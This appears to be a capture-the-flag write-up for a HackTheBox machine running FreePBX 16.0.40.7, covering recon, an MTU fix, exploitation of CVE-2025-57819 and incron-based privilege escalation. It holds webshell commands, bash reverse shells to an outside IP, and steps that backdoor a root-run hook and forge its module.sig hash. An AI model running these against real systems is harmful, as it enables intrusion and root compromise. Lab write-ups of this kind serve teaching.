# Connec-HTB — HackTheBox Writeup

> **OS:** Linux (CentOS) | **Application:** FreePBX 16.0.40.7 | **CVE:** CVE-2025-57819
> **Attack Path:** Unauthenticated SQLi → Cron-injected webshell → incron hook privilege escalation

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Web Enumeration](#2-web-enumeration)
3. [MTU Issue (Important)](#3-mtu-issue-important)
4. [Initial Access — CVE-2025-57819](#4-initial-access--cve-2025-57819)
5. [Privilege Escalation](#5-privilege-escalation)
6. [Flags](#6-flags)
7. [Tools Used](#7-tools-used)

---

## 1. Reconnaissance

### Port Scan

```bash
sudo nmap -p- --min-rate 5000 -Pn 10.129.8.94 -oN connect.txt
```

| Port     | Service | Version                                              |
|----------|---------|------------------------------------------------------|
| 22/tcp   | SSH     | OpenSSH 7.4                                          |
| 80/tcp   | HTTP    | Apache 2.4.6 (CentOS) · OpenSSL/1.0.2k-fips · PHP/7.4.16 |
| 443/tcp  | HTTPS   | Apache 2.4.6 (CentOS) · OpenSSL/1.0.2k-fips · PHP/7.4.16 |

![Port Scan](Port Scanning.png)

---

## 2. Web Enumeration

HTTP on port 80 redirects to `/admin`, which further redirects to `config.php`. Inspecting the TLS certificate on port 443 reveals:

```
commonName = pbxconnect
```

This indicates a **FreePBX** installation. Version confirmation:

```bash
curl -s http://connected.htb/admin/ | grep -i "freepbx\|version"
# Output: FreePBX 16.0.40.7
```

![Web Enumeration](Web Enumeration.png)

---

## 3. MTU Issue (Important)

During enumeration, `config.php` consistently timed out. Investigation revealed an **MTU mismatch** between the VPN tunnel and the target network.

### Diagnosis

```bash
ip link show tun0
# tun0 MTU was 1500 — causing packet fragmentation
```

### Fix

```bash
sudo ip link set dev tun0 mtu 1200
```

> ⚠️ This MTU adjustment was critical. Without it, all subsequent HTTP requests to the target silently fail or timeout. Apply this fix before attempting any exploitation steps.

---

## 4. Initial Access — CVE-2025-57819

### Vulnerability

**FreePBX 16.0.40.7** is vulnerable to an **unauthenticated SQL injection** in `/admin/ajax.php` (CVE-2025-57819). The injection allows an attacker to write a malicious cron job directly into the FreePBX database. Once the cron executes (~2 minutes), it drops a PHP webshell into `/var/www/html/`.

### Exploit

Using the official [watchTowr proof-of-concept](https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819):

```bash
git clone https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819.git
cd watchTowr-vs-FreePBX-CVE-2025-57819
python3 watchTowr-vs-FreePBX-CVE-2025-57819.py -H http://connected.htb/
```

**What happens:**
1. The exploit injects a malicious cron job via SQLi into the FreePBX database.
2. After ~2 minutes, the cron job fires and writes a PHP webshell to the web root.
3. The webshell is accessible at a predictable path.

![Initial Access](Initial Access.png)

### Webshell Verification

```bash
curl -s "http://connected.htb/this-is-an-ioc-not-actually-watchTowr-.php?cmd=id"
# uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

### Reverse Shell

```bash
# Start listener
nc -lvnp 4444

# Trigger reverse shell via webshell (URL-encoded)
curl -s "http://connected.htb/this-is-an-ioc-not-actually-watchTowr-.php?cmd=bash%20-c%20%27bash%20-i%20%3E%26%20/dev/tcp/10.10.15.157/4444%200%3E%261%27"
```

Shell obtained as user **`asterisk`**.

![Reverse Shell](Reverse Shell.png)

---

## 5. Privilege Escalation

### Enumeration

Standard vectors were checked and ruled out:

```bash
sudo -l         # requires password
find / -perm -4000 -type f 2>/dev/null   # nothing useful
find / -writable -type f -user root 2>/dev/null
```

### Key Discovery: incron

```bash
cat /etc/incron.d/sysadmin
# /var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

`sysadmin_manager` (runs as **root**) does the following when triggered by incron:
- Validates module hook signatures via GPG (using `module.sig`)
- Executes hook scripts from `/var/www/html/admin/modules/*/hooks/`

Since hooks execute as root, this is a viable escalation path if we can:
1. Modify a hook we own
2. Update `module.sig` to pass the signature check

### Step 1 — Identify a Writable Hook

```bash
ls -la /var/www/html/admin/modules/ucp/hooks/
# -rwxrwxr-x 1 asterisk asterisk  logrotate
```

The `logrotate` hook is owned and writable by `asterisk`.

![Writable Hook and Backdoor](Identify writable hook and  Backdoor the hook.png)

### Step 2 — Backdoor the Hook

```bash
# Back up original
cp /var/www/html/admin/modules/ucp/hooks/logrotate \
   /var/www/html/admin/modules/ucp/hooks/logrotate.bak

# Replace with reverse shell
cat > /var/www/html/admin/modules/ucp/hooks/logrotate << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/10.10.15.157/4445 0>&1
EOF
```

### Step 3 — Update Module Signature

`sysadmin_manager` checks the SHA256 hash in `module.sig` before executing hooks. We recalculate and patch the signature to match our modified file:

```bash
# Compute new hash
NEW_HASH=$(sha256sum /var/www/html/admin/modules/ucp/hooks/logrotate | awk '{print $1}')
# d2bbe3d0f80c298b55c1f6ef419b97ae06e7b93a2c93873469ffb28cc4cded47

# Patch module.sig
sed -i "s/hooks\/logrotate = .*/hooks\/logrotate = $NEW_HASH/" \
    /var/www/html/admin/modules/ucp/module.sig
```

### Step 4 — Trigger incron and Catch Root Shell

```bash
# Start listener
nc -lvnp 4445

# Trigger incron watcher
touch /var/spool/asterisk/incron/ucp.logrotate
```

incron detects the file change, invokes `sysadmin_manager`, which passes the (now-updated) signature check and executes our backdoored hook — spawning a root shell.

---

## 6. Flags

```bash
# User flag
cat /home/asterisk/user.txt
b43XXXXXXXXXXXXXXXXXXXXXXXXXXXXXX

# Root flag
cat /root/root.txt
c7a639bbXXXXXXXXXXXXXXXXXXXXXXXXX
```

![Flags](Flags.png)

---

## 7. Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `curl` | Web enumeration and webshell interaction |
| watchTowr PoC | CVE-2025-57819 exploitation |
| `netcat` | Reverse shell listener |
| `sha256sum` + `sed` | Signature bypass for incron privesc |

---

## Key Takeaways

- **MTU mismatches** on VPN tunnels can silently break HTTP traffic — always verify if you're getting unexpected timeouts.
- **FreePBX CVE-2025-57819** is a critical unauthenticated RCE; any exposed FreePBX admin panel on this version is trivially compromised.
- **incron** is a less-common but powerful vector — when combined with a GPG signature check that only verifies a hash stored in a writable file, the "security" is illusory.
- The signature bypass (patching `module.sig`) is the non-obvious step that makes the privesc work; a naive attempt without it would fail silently.
